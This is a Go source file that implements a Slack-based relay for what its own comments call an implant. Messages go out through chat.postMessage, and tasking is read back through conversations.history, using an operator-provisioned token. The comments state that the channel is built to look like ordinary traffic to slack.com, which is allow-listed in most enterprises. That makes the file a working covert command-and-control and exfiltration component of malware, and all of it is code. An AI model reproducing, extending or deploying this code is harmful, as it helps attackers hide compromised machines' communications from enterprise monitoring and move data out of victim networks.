package lots

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
)

// SlackBackend relays messages through a Slack channel using the Web API. Post
// calls chat.postMessage; Read calls conversations.history. To egress
// monitoring this is ordinary traffic to slack.com — a destination allow-listed
// in most enterprises.
//
// Auth is a bot/user token (xoxb-…/xoxp-…) with chat:write and
// channels:history (or groups:history) scopes; obtaining it is out of scope for
// the implant (operator provisions it).
//
// Rest-gaps: no history pagination cursor (reads the most recent Limit
// messages), no thread support, and messages are not deleted after reading (the
// Channel/Beacon dedup layer prevents reprocessing). A token with the right
// scopes is assumed — there is no OAuth exchange here.
type SlackBackend struct {
	Token      string       // bot/user OAuth token
	Channel    string       // channel ID (e.g. "C0123ABCD")
	Limit      int          // history messages to read (default 50)
	BaseURL    string       // API base (default https://slack.com/api)
	HTTPClient *http.Client // optional; defaults to the uTLS client
}

// NewSlackBackend builds a Slack backend for the given token and channel ID.
func NewSlackBackend(token, channel string) *SlackBackend {
	return &SlackBackend{Token: token, Channel: channel, Limit: 50, BaseURL: "https://slack.com/api"}
}

func (s *SlackBackend) Name() string { return "slack:" + s.Channel }

func (s *SlackBackend) client() *http.Client { return clientFor(s.HTTPClient, s.BaseURL) }

func (s *SlackBackend) Post(ctx context.Context, content string) error {
	body := map[string]any{"channel": s.Channel, "text": content}
	var resp struct {
		OK    bool   `json:"ok"`
		Error string `json:"error"`
	}
	if err := doJSON(ctx, s.client(), http.MethodPost, s.BaseURL+"/chat.postMessage", bearer(s.Token, nil), body, &resp); err != nil {
		return err
	}
	if !resp.OK {
		return fmt.Errorf("slack post: %s", resp.Error)
	}
	return nil
}

func (s *SlackBackend) Read(ctx context.Context) ([]string, error) {
	limit := s.Limit
	if limit <= 0 {
		limit = 50
	}
	q := url.Values{"channel": {s.Channel}, "limit": {fmt.Sprint(limit)}}
	var resp struct {
		OK       bool   `json:"ok"`
		Error    string `json:"error"`
		Messages []struct {
			Text string `json:"text"`
		} `json:"messages"`
	}
	if err := doJSON(ctx, s.client(), http.MethodGet, s.BaseURL+"/conversations.history?"+q.Encode(), bearer(s.Token, nil), nil, &resp); err != nil {
		return nil, err
	}
	if !resp.OK {
		return nil, fmt.Errorf("slack read: %s", resp.Error)
	}
	out := make([]string, 0, len(resp.Messages))
	for _, m := range resp.Messages {
		out = append(out, m.Text)
	}
	return out, nil
}
